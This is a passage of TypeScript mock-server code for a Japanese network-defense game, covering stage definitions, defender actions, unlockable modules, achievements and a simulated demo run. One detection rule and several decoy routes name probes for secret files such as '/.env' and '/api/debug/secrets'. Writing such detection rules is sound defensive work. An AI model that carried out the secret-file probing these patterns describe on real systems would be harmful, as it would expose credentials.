        best_score: mockGameProgress.best_scores["stage-3"] ?? 0,
        best_rank: mockGameProgress.best_ranks["stage-3"] ?? "",
      },
      {
        id: "stage-4",
        number: 4,
        title: "逃げる孤児プロセス",
        subtitle: "高難度作戦 — setsid 孤児プロセス耐性 × BLACK ICE 即断封じ込め",
        briefing: "孤児プロセスを生み出す暴走タスクとセッションを同時に封じ込める作戦です。",
        max_turns: 10,
        difficulty_mult: 1.75,
        highlights: ["孤児プロセス耐性", "BLACK ICE 隔離", "Canary 遅延"],
        unlocked: unlocked.has("stage-4"),
        coming_soon: false,
        best_score: mockGameProgress.best_scores["stage-4"] ?? 0,
        best_rank: mockGameProgress.best_ranks["stage-4"] ?? "",
      },
      {
        id: "stage-5",
        number: 5,
        title: "ゼロウィンドウ封鎖",
        subtitle: "最終作戦 — 3 体同時侵害・多重 Judgment 割り込み・完全封緘",
        briefing: "3 体の複合脅威と連続割り込みを乗り越え、ABSOLUTE ICE なしで完全封緘を目指す最終作戦です。",
        max_turns: 11,
        difficulty_mult: 2.0,
        highlights: ["3 体同時複合戦", "3 連続 Judgment", "完全耐量子封緘"],
        unlocked: unlocked.has("stage-5"),
        coming_soon: false,
        best_score: mockGameProgress.best_scores["stage-5"] ?? 0,
        best_rank: mockGameProgress.best_ranks["stage-5"] ?? "",
      },
    ],
    actions: [
      {
        id: "cert_inspect",
        name: "CERT 調査",
        ap_cost: 1,
        target_kind: "any_node",
        description: "ノードの通信・プロセス連鎖を掘り下げ、正常か侵害源かを確定（証拠 +15%）",
        risk_note: "副作用なし（AP 1 消費）",
      },
      {
        id: "deploy_canary",
        name: "Canary 設置",
        ap_cost: 1,
        target_kind: "decoy",
        description: "おとりルートへ検証可能ハニートークンを配置（最大 2 箇所）",
        risk_note: "既に設置済みのルートは不可",
      },
      {
        id: "shadow_mirror",
        name: "Mirror Hall（Shadow 化）",
        ap_cost: 2,
        target_kind: "session",
        description: "セッションを偽廊下へ誘導し、流出を止めつつ毎ターン証拠を収集",
        risk_note: "正常セッション誤適用で Uptime -20%",
      },
      {
        id: "apply_aegis_rule",
        name: "AegisLoop ルール適用",
        ap_cost: 1,
        target_kind: "rule",
        description: "候補検知ルールを適用し、毎ターン TP/FP を評価",
        risk_note: "広すぎるルールは FP で Uptime 低下",
      },
      {
        id: "blue_ice_block",
        name: "BLUE ICE 遮断",
        ap_cost: 1,
        target_kind: "any_node",
        description: "対象ノードの外部通信を 1 ターン一時停止",
        risk_note: "正常ノード遮断で Uptime -10%",
      },
      {
        id: "red_ice_revoke",
        name: "RED ICE 失効",
        ap_cost: 2,
        target_kind: "session",
        description: "侵害セッションの JWT jti を即失効・強制切断して排除",
        risk_note: "正常セッション誤爆で Uptime -25%",
      },
      {
        id: "black_ice_kill",
        name: "BLACK ICE 隔離",
        ap_cost: 2,
        target_kind: "task",
        description: "暴走タスクを永続隔離・排除",
        risk_note: "正常タスク誤爆で Uptime -25%",
      },
      {
        id: "absolute_ice",
        name: "ABSOLUTE ICE 緊急封鎖",
        ap_cost: 0,
        target_kind: "global",
        description: "全脅威を即座に強制凍結（確認入力 LOCKDOWN 必須）",
        risk_note: "Uptime 強制 10%・最大評価 C・次ステージ未解放",
      },
    ],
    modules: [
      {
        id: "deep_packet_lens",
        name: "Deep Packet Lens",
        unlock_hint: "Stage 1 クリア",
        effect: "各ターン開始時、ランダム 1 ノードに不審兆候のヒントを表示",
        unlocked: (mockGameProgress.unlocked_modules ?? []).includes("deep_packet_lens"),
      },
      {
        id: "layered_corridor",
        name: "Layered Mirror Corridor",
        unlock_hint: "Stage 2 を A ランク以上",
        effect: "Mirror Hall の Suspicion 上昇を 20% 緩やかにし、証拠採取を伸ばす",
        unlocked: (mockGameProgress.unlocked_modules ?? []).includes("layered_corridor"),
      },
      {
        id: "aegis_dry_run",
        name: "Aegis Dry-Run Sandbox",
        unlock_hint: "Stage 3 で FP=0 クリア",
        effect: "候補ルール適用前に tuning ログに対する試算 TP/FP を表示",
        unlocked: (mockGameProgress.unlocked_modules ?? []).includes("aegis_dry_run"),
      },
      {
        id: "zero_latency_reflex",
        name: "Zero-Latency Reflex",
        unlock_hint: "Judgment 累計 10 問正解",
        effect: "Judgment 緊急割り込みの制限時間を +5 秒延長",
        unlocked: (mockGameProgress.unlocked_modules ?? []).includes("zero_latency_reflex"),
      },
      {
        id: "isolated_task_launcher",
        name: "Isolated Task Launcher",
        unlock_hint: "Stage 4 クリア",
        effect: "BLACK ICE 隔離の消費 AP を 2 → 1 に軽減",
        unlocked: (mockGameProgress.unlocked_modules ?? []).includes("isolated_task_launcher"),
      },
      {
        id: "overclocked_bus",
        name: "Overclocked Command Bus",
        unlock_hint: "Stage 5 クリア",
        effect: "3 ターンごとに最大 AP +1（4 AP ターン発生）",
        unlocked: (mockGameProgress.unlocked_modules ?? []).includes("overclocked_bus"),
      },
    ],
    achievements: [
      { id: "first_seal", name: "初陣の封緘", description: "Stage 1 をクリア", unlocked: mockGameProgress.achievements.includes("初陣の封緘") },
      { id: "mirror_master", name: "鏡の魔術師", description: "Mirror Hall で証拠 50% 以上収集", unlocked: mockGameProgress.achievements.includes("鏡の魔術師") },
      { id: "zero_fp", name: "無傷の外科医", description: "FP=0・誤 ICE=0 でクリア", unlocked: mockGameProgress.achievements.includes("無傷の外科医") },
      { id: "pq_sealed", name: "耐量子封緘完了", description: "Evidence 100% で作戦完了", unlocked: mockGameProgress.achievements.includes("耐量子封緘完了") },
      { id: "judgment_eye", name: "汚染見抜き", description: "Judgment 5 連続正解", unlocked: mockGameProgress.achievements.includes("汚染見抜き") },
      { id: "no_panic", name: "冷静な指揮官", description: "ABSOLUTE ICE 未使用で Stage 3 クリア", unlocked: mockGameProgress.achievements.includes("冷静な指揮官") },
      { id: "orphan_hunter", name: "孤児狩り", description: "Stage 4 で孤児プロセス脱出 0 でクリア", unlocked: mockGameProgress.achievements.includes("孤児狩り") },
      { id: "full_s", name: "全作戦 S 制覇", description: "全 5 ステージで S ランク達成", unlocked: mockGameProgress.achievements.includes("全作戦 S 制覇") },
      { id: "endless_10", name: "耐久の防壁", description: "Endless Defense で Wave 10 到達", unlocked: mockGameProgress.achievements.includes("耐久の防壁") },
      { id: "absolute_survivor", name: "最後の手段", description: "ABSOLUTE ICE で BREACH 回避", unlocked: mockGameProgress.achievements.includes("最後の手段") },
    ],
    endless_unlocked: unlocked.has("stage-4") || unlocked.has("endless") || Boolean(mockGameProgress.best_ranks["stage-3"]),
    daily_seed: 20261210,
    llm_profiles: [],
    progress: structuredClone(mockGameProgress),
  };
}

function createMockGameRun(stageID: string): GameRunState {
  const id = mockGameNextRunId++;
  const run: GameRunState = {
    run_id: id,
    mode: "campaign",
    stage_id: stageID,
    stage_number: 1,
    stage_title: "静かな侵入者",
    stage_briefing:
      "デモモード：社内ゲートウェイ上の不審なセッションを特定し、証拠を封緘して排除してください。",
    difficulty_mult: 1.0,
    simulation_only: true,
    turn: 1,
    max_turns: 8,
    phase: "COMMAND",
    status: "active",
    outcome: "",
    highest_ice: "WHITE_ICE",
    exfiltration: 0,
    uptime: 100,
    evidence: 0,
    ap: 3,
    max_ap: 3,
    score: 0,
    rank: "",
    perfect_seal: false,
    used_absolute_ice: false,
    judgment_combo: 0,
    max_judgment_combo: 0,
    correct_judgments: 0,
    wrong_judgments: 0,
    total_tp: 0,
    total_fp: 0,
    misclick_ice: 0,
    mirror_evidence: 0,
    nodes: [
      {
        id: "sess-ops",
        name: "sess-ops-01",
        kind: "session",
        role: "社内運用ポータルセッション",
        status: "active",
        signals: ["定期 GET /api/orders/summary (200 OK)"],
        revealed: false,
        in_mirror_hall: false,
        suspicion: 0,
        blocked_this_turn: false,
        canary_tripped: false,
      },
      {
        id: "sess-intruder",
        name: "sess-edge-19",
        kind: "session",
        role: "外部経由 API セッション",
        status: "active",
        signals: ["/.env および /api/debug/secrets への連続探索を観測"],
        revealed: false,
        in_mirror_hall: false,
        suspicion: 0,
        blocked_this_turn: false,
        canary_tripped: false,
      },
    ],
    deployed_canaries: [],
    available_decoys: ["/.env", "/api/debug/secrets", "/backup.sql"],
    rule_candidates: [
      {
        id: "s1-rule-precise",
        name: "秘密エクスポート精密検知",
        description: "秘密取得パスと異常ツール UA の組み合わせを捕捉します。",
        source: "",
        rule_summary: '(path == "/.env" OR path contains "/api/debug/secrets") AND actor_kind == "scanner"',
      },
    ],
    active_rule_id: "",
    copilot_note: "デモモード：まずは CERT 調査で未調査ノードの正体を確かめましょう。",
    logs: [
      {
        turn: 1,
        kind: "telemetry",
        severity: "info",
        message: "作戦開始：Stage 1「静かな侵入者」（デモモード・本番非接続）",
      },
    ],
    audit_chain: [
      {
        seq: 1,
        turn: 1,
        ice_level: "WHITE_ICE",
        action: "mission_start",
        summary: "Stage 1 デモ作戦を開始",
        prev_hash: "genesis",
        hash: "00000001demo8a7c3f2e19b04d5c6a7f8e90123456789abcdef0123456789abcd",
      },
    ],
    audit_chain_valid: true,
  };
  mockGameRuns.set(id, run);
  mockGameHistory.unshift({
    id,
    mode: run.mode,
    stage_id: run.stage_id,
    status: run.status,
    outcome: run.outcome,
    rank: run.rank,
    score: run.score,
    turns: run.turn,
    used_absolute: false,
    started_at: new Date().toISOString(),
  });
  return run;
}

function handleMockGame(seg: string[], method: string, body?: unknown): unknown {
  const sub = seg[1] ?? "";
  if (sub === "catalog" && method === "GET") {
    return buildMockGameCatalog();
  }
  if (sub === "history" && method === "GET") {
    return { items: structuredClone(mockGameHistory.slice(0, 20)) };
  }
  if (sub === "runs" && seg.length === 2 && method === "POST") {
    const req = (body && typeof body === "object" ? body : {}) as { stage_id?: string };
    const stageID = req.stage_id || "stage-1";
    if (!mockGameProgress.unlocked_stages.includes(stageID)) {
      throw new Error("このステージはまだ解放されていません");
    }
    const run = createMockGameRun(stageID);
    return { run: structuredClone(run), progress: structuredClone(mockGameProgress) };
  }
  if (sub === "runs" && seg.length >= 3) {
    const id = Number(seg[2]);
    const run = mockGameRuns.get(id);
    if (!run) throw new Error("作戦記録が見つかりません");
    const actionSeg = seg[3] ?? "";
    if (!actionSeg && method === "GET") {
      return { run: structuredClone(run) };
    }
    if (actionSeg === "action" && method === "POST") {
      const req = (body && typeof body === "object" ? body : {}) as {
        action?: GameActionID;
        target_id?: string;
        decoy_route?: string;
        rule_candidate_id?: string;
        confirm?: string;
      };
      if (run.status !== "active") throw new Error("この作戦はすでに終了しています");
      if (req.action === "absolute_ice") {
        if ((req.confirm ?? "").trim() !== "LOCKDOWN") throw new Error("確認文字列 LOCKDOWN が必要です");
        run.used_absolute_ice = true;
        run.highest_ice = "ABSOLUTE_ICE";
        run.uptime = 10;
        run.status = "won";
        run.phase = "FINISHED";
        run.outcome = "ABSOLUTE_SURVIVAL";
        run.rank = "C";
        run.score = 1200;
        run.debrief_summary = "緊急封鎖生還（ランク C・デモモード）";
        mockGameProgress.total_clears += 1;
        mockGameProgress.total_runs += 1;
        if (!mockGameProgress.best_ranks[run.stage_id]) {
          mockGameProgress.best_ranks[run.stage_id] = "C";
        }
        mockGameProgress.best_scores[run.stage_id] = Math.max(
          mockGameProgress.best_scores[run.stage_id] ?? 0,
          run.score,
        );
        const hist = mockGameHistory.find((h) => h.id === run.run_id);
        if (hist) {
          hist.status = run.status;
          hist.outcome = run.outcome;
          hist.rank = run.rank;
          hist.score = run.score;
          hist.turns = run.turn;
          hist.used_absolute = true;
          hist.finished_at = new Date().toISOString();
        }
      } else if (req.action === "cert_inspect" && run.ap >= 1) {
        const node = run.nodes.find((n) => n.id === req.target_id);
        if (!node) throw new Error("対象ノードが見つかりません");
        run.ap -= 1;
        node.revealed = true;
        node.truth = node.id === "sess-intruder" ? "hostile" : "benign";
        run.evidence = Math.min(100, run.evidence + 15);
        run.logs.push({
          turn: run.turn,
          kind: "telemetry",
          severity: node.truth === "hostile" ? "warn" : "info",
          message: `CERT 調査完了 [${node.name}]（デモモード）`,
        });
      } else if (req.action === "red_ice_revoke" && run.ap >= 2) {
        const node = run.nodes.find((n) => n.id === req.target_id);
        if (!node) throw new Error("対象ノードが見つかりません");
        run.ap -= 2;
        if (node.id === "sess-intruder") {
          node.status = "eliminated";
          node.revealed = true;
          node.truth = "hostile";
          run.highest_ice = "RED_ICE";
          run.status = "won";
          run.phase = "FINISHED";
          run.outcome = "CONTAINED";
          run.rank = "A";
          run.score = 6200;
          run.debrief_summary = "作戦成功（デモモード）：侵害セッションを排除しました。";
          if (!mockGameProgress.unlocked_stages.includes("stage-2")) {
            mockGameProgress.unlocked_stages.push("stage-2");
          }
          mockGameProgress.total_clears += 1;
          mockGameProgress.total_runs += 1;
          mockGameProgress.best_ranks[run.stage_id] = "A";
          mockGameProgress.best_scores[run.stage_id] = Math.max(
            mockGameProgress.best_scores[run.stage_id] ?? 0,
            run.score,
          );
          const hist = mockGameHistory.find((h) => h.id === run.run_id);
          if (hist) {
            hist.status = run.status;
            hist.outcome = run.outcome;
            hist.rank = run.rank;
            hist.score = run.score;
            hist.turns = run.turn;
            hist.finished_at = new Date().toISOString();
          }
        } else {
          run.uptime = Math.max(0, run.uptime - 25);
          run.misclick_ice += 1;
        }
      } else if (run.ap >= 1) {
        run.ap -= 1;
        if (req.decoy_route && !run.deployed_canaries.includes(req.decoy_route)) {
          run.deployed_canaries.push(req.decoy_route);
        }
        if (req.rule_candidate_id) {
          run.active_rule_id = req.rule_candidate_id;
        }
      } else {
        throw new Error("AP が不足しています");
      }
      return { run: structuredClone(run), progress: structuredClone(mockGameProgress) };
    }
    if (actionSeg === "resolve" && method === "POST") {
      if (run.status !== "active") throw new Error("この作戦はすでに終了しています");
      run.turn += 1;
      run.ap = run.max_ap;
      run.exfiltration = Math.min(100, run.exfiltration + 8);
      run.logs.push({
        turn: run.turn,
        kind: "telemetry",
        severity: "warn",
        message: "不審シグナル増大 [未特定ノード]：偵察から実行準備（STAGING）へ移行した兆候。",
      });
      return { run: structuredClone(run), progress: structuredClone(mockGameProgress) };
    }
    if (actionSeg === "interrupt" && method === "POST") {
      const result: GameInterruptResult = {
        interrupt_id: run.pending_interrupt?.id ?? "demo-int",
        choice: "deny",
        expected: "deny",
        correct: true,
        timed_out: false,
        explanation: "デモモード応答",
        combo: 1,
        delta_exfil: 0,
        delta_uptime: 0,
        delta_evidence: 10,
      };
      run.pending_interrupt = undefined;
      run.phase = "COMMAND";
      return { run: structuredClone(run), result, progress: structuredClone(mockGameProgress) };
    }
  }
  return {};
}
